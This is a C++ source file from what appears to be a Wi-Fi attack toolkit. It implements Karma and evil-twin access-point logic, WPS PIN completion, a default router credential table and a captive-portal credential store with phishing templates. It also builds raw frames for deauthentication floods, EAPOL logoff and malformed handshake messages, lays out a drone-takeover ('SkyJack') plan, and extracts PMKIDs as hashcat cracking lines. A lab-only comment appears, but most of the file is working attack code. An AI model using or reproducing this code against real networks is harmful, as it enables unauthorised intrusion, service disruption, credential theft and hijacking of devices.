#include "wifi_attacks.h"
#include "wifi_frames.h"

#include <cctype>
#include <cstdio>
#include <cstring>

// Implementation notes: see wifi_attacks.h provenance block. All frame
// layouts are the public IEEE 802.11 / 802.1X / PCAP formats.

namespace redwifi {
namespace {
void put_mac(std::vector<uint8_t> &f, std::size_t off, const uint8_t m[6]) {
    std::memcpy(f.data() + off, m, 6);
}
void put_u16le(std::vector<uint8_t> &f, uint16_t v) {
    f.push_back(static_cast<uint8_t>(v & 0xFF));
    f.push_back(static_cast<uint8_t>(v >> 8));
}
void put_u32le(std::vector<uint8_t> &f, uint32_t v) {
    for (int i = 0; i < 4; ++i) f.push_back(static_cast<uint8_t>(v >> (8 * i)));
}
void put_u16be(std::vector<uint8_t> &f, uint16_t v) {
    f.push_back(static_cast<uint8_t>(v >> 8));
    f.push_back(static_cast<uint8_t>(v & 0xFF));
}
std::string hex_lower(const uint8_t *p, std::size_t n) {
    static const char *k = "0123456789abcdef";
    std::string s; s.reserve(n * 2);
    for (std::size_t i = 0; i < n; ++i) { s += k[p[i] >> 4]; s += k[p[i] & 15]; }
    return s;
}
int hexval(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}
}  // namespace

bool mac_eq(const uint8_t a[6], const uint8_t b[6]) { return std::memcmp(a, b, 6) == 0; }
std::string mac_str(const uint8_t m[6]) {
    char b[18];
    std::snprintf(b, sizeof(b), "%02x:%02x:%02x:%02x:%02x:%02x",
                  m[0], m[1], m[2], m[3], m[4], m[5]);
    return b;
}
bool parse_mac(const std::string &s, uint8_t out[6]) {
    if (s.size() != 17) return false;
    for (int i = 0; i < 6; ++i) {
        int hi = hexval(s[i * 3]), lo = hexval(s[i * 3 + 1]);
        if (hi < 0 || lo < 0) return false;
        if (i < 5 && s[i * 3 + 2] != ':') return false;
        out[i] = static_cast<uint8_t>(hi * 16 + lo);
    }
    return true;
}

// ---------- M81 / M408 / M278 ----------
bool karma_responds(const ProbeObs &p, bool aggressive) {
    if (p.ssid.empty()) return aggressive;  // wildcard probe
    return true;
}
TwinPlan evil_twin_plan(const ApInfo &target, bool deauth_first) {
    TwinPlan t; t.clone = target; t.deauth_first = deauth_first;
    t.twin_channel = target.channel;
    return t;
}
bool twin_auto_spawn(const std::vector<ProbeObs> &probes, const std::string &ssid,
                     std::size_t threshold) {
    if (ssid.empty() || threshold == 0) return false;
    // Distinct stations probing for this SSID.
    std::vector<std::array<uint8_t, 6>> seen;
    for (const auto &p : probes) {
        if (p.ssid != ssid) continue;
        std::array<uint8_t, 6> m; std::memcpy(m.data(), p.station, 6);
        bool dup = false;
        for (auto &s : seen) if (s == m) { dup = true; break; }
        if (!dup) seen.push_back(m);
    }
    return seen.size() >= threshold;
}

// ---------- M84 set ----------
bool wps_pin_valid(const std::string &pin) {
    if (pin.size() != 8) return false;
    for (char c : pin) if (!std::isdigit(static_cast<unsigned char>(c))) return false;
    int acc = 3 * (pin[0] - '0') + (pin[1] - '0') + 3 * (pin[2] - '0') +
              (pin[3] - '0') + 3 * (pin[4] - '0') + (pin[5] - '0') +
              3 * (pin[6] - '0');
    int check = (10 - (acc % 10)) % 10;
    return check == (pin[7] - '0');
}
std::string wps_pin_complete(const std::string &first7) {
    if (first7.size() != 7) return "";
    for (char c : first7) if (!std::isdigit(static_cast<unsigned char>(c))) return "";
    for (char d = '0'; d <= '9'; ++d) {
        std::string p = first7 + d;
        if (wps_pin_valid(p)) return p;
    }
    return "";
}
std::vector<std::string> default_creds_for(const std::string &vendor) {
    // Small built-in table in DPWO's published data shape (vendor ->
    // factory default admin pairs). Own devices / own lab only.
    struct Row { const char *kw; std::vector<std::string> creds; };
    static const Row kRows[] = {
        {"netgear", {"admin:password", "admin:1234"}},
        {"linksys", {"admin:admin", ":admin"}},
        {"tp-link", {"admin:admin"}},
        {"d-link", {"admin:", "admin:admin"}},
        {"asus", {"admin:admin"}},
        {"zyxel", {"admin:1234"}},
    };
    std::string v = vendor;
    for (auto &c : v) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    for (const auto &r : kRows)
        if (v.find(r.kw) != std::string::npos) return r.creds;
    return {};
}
std::vector<std::string> attack_surface(const SecInfo &s) {
    std::vector<std::string> out;
    if (s.wep) out.push_back("M84 WEP: IV-collection crack surface (legacy, broken)");
    if (s.wpa && !s.wpa2 && !s.wpa3) out.push_back("M84 WPA/TKIP: Beck-Tews class surface");
    if (s.wpa2 && !s.pmf) out.push_back("M84 WPA2 no-PMF: deauth + handshake capture applies (M104/M91)");
    if (s.transition) out.push_back("M84 WPA3 transition: downgrade surface to WPA2");
    if (s.wpa3 && s.pmf) out.push_back("M84 WPA3+PMF: management-frame attacks blocked; test GTK/client isolation (M273)");
    if (s.wps) out.push_back("M452 WPS enabled: PIN audit applies (M452)");
    if (out.empty()) out.push_back("M84: no known attack surface in advertised security");
    return out;
}
std::vector<TimedStep> gtk_test_plan() {
    return {{"send GTK rekey (group key handshake msg 1/2)", 0},
            {"replay same GTK frame with old replay counter", 50},
            {"watch for client accepting stale group key", 200},
            {"restore normal rekey; log verdict", 0}};
}

// ---------- M101 Evil Portal ----------
bool portal_config_valid(const PortalConfig &c, std::string &why) {
    if (c.ssid.empty() || c.ssid.size() > 32) { why = "SSID must be 1..32 chars"; return false; }
    if (!c.password.empty() && c.password.size() < 8) { why = "AP password must be >=8 chars or empty (open)"; return false; }
    bool known = false;
    for (const auto &t : portal_templates()) if (t == c.templ) known = true;
    if (!known) { why = "template not in library"; return false; }
    why = "";
    return true;
}
const std::vector<std::string> &portal_templates() {
    static const std::vector<std::string> k = {
        "generic-login", "router-update", "hotel-wifi", "coffee-shop", "blank-custom"};
    return k;
}
bool CredStore::add(const std::string &user, const std::string &pass) {
    if (entries.size() >= kCap) return false;
    entries.emplace_back(user, pass);
    return true;
}
std::string CredStore::dump() const {
    std::string s;
    for (const auto &e : entries) { s += e.first; s += ":"; s += e.second; s += "\n"; }
    return s;
}

// ---------- M104 flow steps ----------
std::vector<uint8_t> build_eapol_logoff(const uint8_t ap[6], const uint8_t client[6]) {
    // 802.11 data frame carrying an EAPOL logoff (802.1X, type logoff=2,
    // length 0) in an LLC/SNAP wrapper, ethertype 0x888E.
    std::vector<uint8_t> f;
    f.reserve(24 + 8 + 4);
    f.push_back(0x08); f.push_back(0x02);          // data, ToDS=0 FromDS=1
    put_u16le(f, 0);                                // duration
    f.insert(f.end(), client, client + 6);         // addr1 = client
    f.insert(f.end(), ap, ap + 6);                 // addr2 = AP
    f.insert(f.end(), ap, ap + 6);                 // addr3 = AP
    put_u16le(f, 0);                                // seq
    const uint8_t snap[8] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
    f.insert(f.end(), snap, snap + 8);
    f.push_back(0x01);  // EAPOL version
    f.push_back(0x02);  // EAPOL type: logoff
    put_u16be(f, 0);    // length 0
    (void)sizeof(snap);
    return f;
}
const std::vector<DosVariant> &dos_variants() {
    static const std::vector<DosVariant> k = {
        {"M104", "deauth broadcast", 10},
        {"M583", "deauth targeted flood", 50},
        {"M583", "auth request flood", 50},
        {"M583", "association flood", 25},
    };
    return k;
}
std::vector<std::size_t> select_targets(std::size_t count,
                                        const std::vector<bool> &checked) {
    std::vector<std::size_t> out;
    for (std::size_t i = 0; i < count && i < checked.size(); ++i)
        if (checked[i]) out.push_back(i);
    return out;
}

// ---------- M125 flow steps ----------
bool SsidList::add(const std::string &s) {
    if (s.empty() || s.size() > 32 || ssids.size() >= kCap) return false;
    ssids.push_back(s);
    return true;
}
void SsidList::generate(std::size_t n, uint32_t &rng) {
    for (std::size_t i = 0; i < n; ++i) add(random_ssid(rng));
}
std::string SsidList::save() const {
    std::string s;
    for (const auto &x : ssids) { s += x; s += "\n"; }
    return s;
}
bool SsidList::load(const std::string &text) {
    SsidList tmp;
    std::size_t pos = 0;
    while (pos <= text.size()) {
        std::size_t nl = text.find('\n', pos);
        std::string line = text.substr(pos, nl == std::string::npos ? nl : nl - pos);
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (!line.empty() && !tmp.add(line)) return false;
        if (nl == std::string::npos) break;
        pos = nl + 1;
    }
    ssids = tmp.ssids;
    return true;
}
std::vector<std::string> clone_spam_ssids(const std::vector<ApInfo> &aps) {
    std::vector<std::string> out;
    for (const auto &ap : aps) {
        if (ap.ssid.empty()) continue;
        std::string c = ap.ssid.substr(0, 28) + " [2]";
        out.push_back(c);
    }
    return out;
}
std::vector<uint8_t> build_probe_request(const uint8_t station[6],
                                         const std::string &ssid) {
    std::vector<uint8_t> f;
    f.push_back(0x40); f.push_back(0x00);            // mgmt, probe request
    put_u16le(f, 0);
    f.insert(f.end(), kBroadcastMac, kBroadcastMac + 6);
    f.insert(f.end(), station, station + 6);
    f.insert(f.end(), kBroadcastMac, kBroadcastMac + 6);
    put_u16le(f, 0);
    std::string s = ssid.substr(0, 32);
    f.push_back(0); f.push_back(static_cast<uint8_t>(s.size()));
    f.insert(f.end(), s.begin(), s.end());
    const uint8_t rates[9] = {1, 8, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48};
    f.insert(f.end(), rates, rates + 9);
    return f;
}

// ---------- M132 set ----------
namespace {
std::vector<uint8_t> mgmt_hdr(uint8_t fc0, const uint8_t ap[6], const uint8_t dest[6]) {
    std::vector<uint8_t> f;
    f.push_back(fc0); f.push_back(0x00);
    put_u16le(f, 0);
    f.insert(f.end(), dest, dest + 6);
    f.insert(f.end(), ap, ap + 6);
    f.insert(f.end(), ap, ap + 6);
    put_u16le(f, 0);
    return f;
}
}  // namespace
std::vector<uint8_t> build_csa_action(const uint8_t ap[6], const uint8_t dest[6],
                                      uint8_t new_channel, uint8_t count) {
    auto f = mgmt_hdr(0xD0, ap, dest);               // action frame
    f.push_back(0);                                   // category: spectrum mgmt
    f.push_back(4);                                   // action: CSA announcement
    f.push_back(36);                                  // element: CSA
    f.push_back(3);                                   // length
    f.push_back(0);                                   // channel switch mode
    f.push_back(new_channel);
    f.push_back(count);
    return f;
}
std::vector<uint8_t> build_beacon_csa(const ApInfo &ap, uint8_t new_channel,
                                      uint8_t count) {
    auto f = build_beacon_frame(ap.ssid, ap.bssid, ap.channel);
    f.push_back(36); f.push_back(3); f.push_back(0);
    f.push_back(new_channel); f.push_back(count);
    return f;
}
std::vector<uint8_t> build_bad_eapol(BadMsg kind, const uint8_t ap[6],
                                     const uint8_t client[6]) {
    // EAPOL-Key (message 1 shape) with one named corruption (M130).
    std::vector<uint8_t> f;
    f.push_back(0x01);              // EAPOL version
    f.push_back(0x03);              // EAPOL type: Key
    std::vector<uint8_t> key(95, 0);
    key[0] = 0x02;                  // key descriptor type: RSN
    uint16_t key_info = 0x008A;     // pairwise, ack set
    key[1] = static_cast<uint8_t>(key_info >> 8);
    key[2] = static_cast<uint8_t>(key_info & 0xFF);
    key[3] = 0x00; key[4] = 0x10;   // key length 16
    key[12] = 0x01;                 // replay counter low byte = 1
    switch (kind) {
        case BadMsg::kBadMic: key[81] ^= 0xFF; break;         // MIC field corrupt
        case BadMsg::kBadReplay: key[5] = 0xFF; key[6] = 0xFF; key[7] = 0xFF; key[8] = 0xFF; break;
        case BadMsg::kBadKeyInfo: key[1] = 0xFF; key[2] = 0xFF; break;
        case BadMsg::kTruncated: key.resize(40); break;
    }
    put_u16be(f, static_cast<uint16_t>(key.size()));
    f.insert(f.end(), key.begin(), key.end());
    (void)ap; (void)client;
    return f;
}
const char *bad_msg_name(BadMsg k) {
    switch (k) {
        case BadMsg::kBadMic: return "bad MIC";
        case BadMsg::kBadReplay: return "bad replay counter";
        case BadMsg::kBadKeyInfo: return "bad key info";
        case BadMsg::kTruncated: return "truncated key data";
    }
    return "?";
}
std::vector<TimedStep> assoc_sleep_plan() {
    return {{"send association request with listen interval max", 0},
            {"AP buffers frames for the sleeping station", 100},
            {"send PS-Poll spoofed from station MAC", 50},
            {"log buffered-frame release verdict", 0}};
}
std::vector<uint8_t> quiet_ie(uint8_t count, uint8_t period,
                              uint16_t duration, uint16_t offset) {
    std::vector<uint8_t> f = {40, 6, count, period};
    put_u16le(f, duration);
    put_u16le(f, offset);
    return f;
}

// ---------- M436 SkyJack ----------
DroneHit identify_drone(const ApInfo &ap) {
    static const uint8_t kOui[][3] = {
        {0x00, 0x12, 0x1C},  // Parrot (published OUI)
        {0x60, 0x60, 0x1F},  // DJI (published OUI)
        {0x90, 0x03, 0xB7},  // Parrot alternate
    };
    static const char *kVendors[] = {"Parrot", "DJI", "Parrot"};
    for (std::size_t i = 0; i < 3; ++i)
        if (std::memcmp(ap.bssid, kOui[i], 3) == 0) return {true, kVendors[i]};
    std::string s = ap.ssid;
    for (auto &c : s) c = static_cast<char>(std::tolower(static_cast<unsigned char>(c)));
    if (s.rfind("ardrone", 0) == 0 || s.rfind("parrot", 0) == 0) return {true, "Parrot"};
    if (s.rfind("dji", 0) == 0 || s.find("mavic") != std::string::npos ||
        s.find("phantom") != std::string::npos) return {true, "DJI"};
    return {false, ""};
}
std::vector<TimedStep> skyjack_plan(const ApInfo &drone) {
    (void)drone;
    return {{"deauth controller link on the drone AP (M104 flow)", 0},
            {"connect to the drone AP as the new controller", 500},
            {"log link state; land command is a bench step, never auto", 0}};
}

// ---------- M90 capture ----------
FrameMeta meta_from_frame(const uint8_t *frame, std::size_t len,
                          int8_t rssi, uint8_t channel) {
    FrameMeta m; m.rssi = rssi; m.channel = channel;
    if (len < 2) return m;
    uint8_t type = (frame[0] >> 2) & 0x3, subtype = (frame[0] >> 4) & 0xF;
    if (type == 1) {  // control frames
        m.rts = subtype == 11; m.cts = subtype == 12; m.ack = subtype == 13;
    }
    m.rate_mbps_x2 = 12;  // 6 Mbps default OFDM rate label for the log line
    return m;
}
std::vector<uint8_t> pcap_global_header_linktype(uint32_t linktype) {
    std::vector<uint8_t> h;
    put_u32le(h, 0xA1B2C3D4);
    put_u16le(h, 2); put_u16le(h, 4);
    put_u32le(h, 0); put_u32le(h, 0);
    put_u32le(h, 65535);
    put_u32le(h, linktype);
    return h;
}
std::vector<uint8_t> pcap_global_header() { return pcap_global_header_linktype(105); }
void pcap_append_record(std::vector<uint8_t> &out, uint32_t ts_sec,
                        uint32_t ts_usec, const uint8_t *frame, std::size_t len) {
    put_u32le(out, ts_sec); put_u32le(out, ts_usec);
    put_u32le(out, static_cast<uint32_t>(len));
    put_u32le(out, static_cast<uint32_t>(len));
    out.insert(out.end(), frame, frame + len);
}

// ---------- M91 capture ----------
bool extract_pmkid(const uint8_t *rsn_ie_body, std::size_t len,
                   uint8_t pmkid_out[16]) {
    // RSN IE body: version(2) group cipher(4) pairwise count(2)+list,
    // AKM count(2)+list, caps(2), PMKID count(2)+list.
    std::size_t off = 2 + 4;
    if (len < off + 2) return false;
    uint16_t pc = static_cast<uint16_t>(rsn_ie_body[off] | (rsn_ie_body[off + 1] << 8));
    off += 2 + static_cast<std::size_t>(pc) * 4;
    if (len < off + 2) return false;
    uint16_t ac = static_cast<uint16_t>(rsn_ie_body[off] | (rsn_ie_body[off + 1] << 8));
    off += 2 + static_cast<std::size_t>(ac) * 4 + 2;  // + RSN caps
    if (len < off + 2) return false;
    uint16_t kc = static_cast<uint16_t>(rsn_ie_body[off] | (rsn_ie_body[off + 1] << 8));
    off += 2;
    if (kc == 0 || len < off + 16) return false;
    std::memcpy(pmkid_out, rsn_ie_body + off, 16);
    return true;
}
bool auto_capture_worth_it(const ApInfo &ap, bool has_clients) {
    return !ap.open && has_clients;
}
std::string hex_bytes(const uint8_t *p, std::size_t n) { return hex_lower(p, n); }
std::string hashcat_22000_pmkid(const uint8_t pmkid[16], const uint8_t ap[6],
                                const uint8_t sta[6], const std::string &essid) {
    std::string s = "WPA*02*";
    s += hex_lower(pmkid, 16); s += "*";
    s += hex_lower(ap, 6); s += "*";
    s += hex_lower(sta, 6); s += "*";
    s += hex_lower(reinterpret_cast<const uint8_t *>(essid.data()), essid.size());
    s += "**";
    return s;
}

// ---------- M99 serial stream ----------
std::vector<std::vector<uint8_t>> serial_chunks(const std::vector<uint8_t> &pcap,
                                                std::size_t chunk_size) {
    std::vector<std::vector<uint8_t>> out;
    if (chunk_size == 0) return out;
    for (std::size_t off = 0; off < pcap.size(); off += chunk_size) {
        std::size_t n = pcap.size() - off < chunk_size ? pcap.size() - off : chunk_size;
        out.emplace_back(pcap.begin() + off, pcap.begin() + off + n);
    }
    return out;
}

}  // namespace redwifi
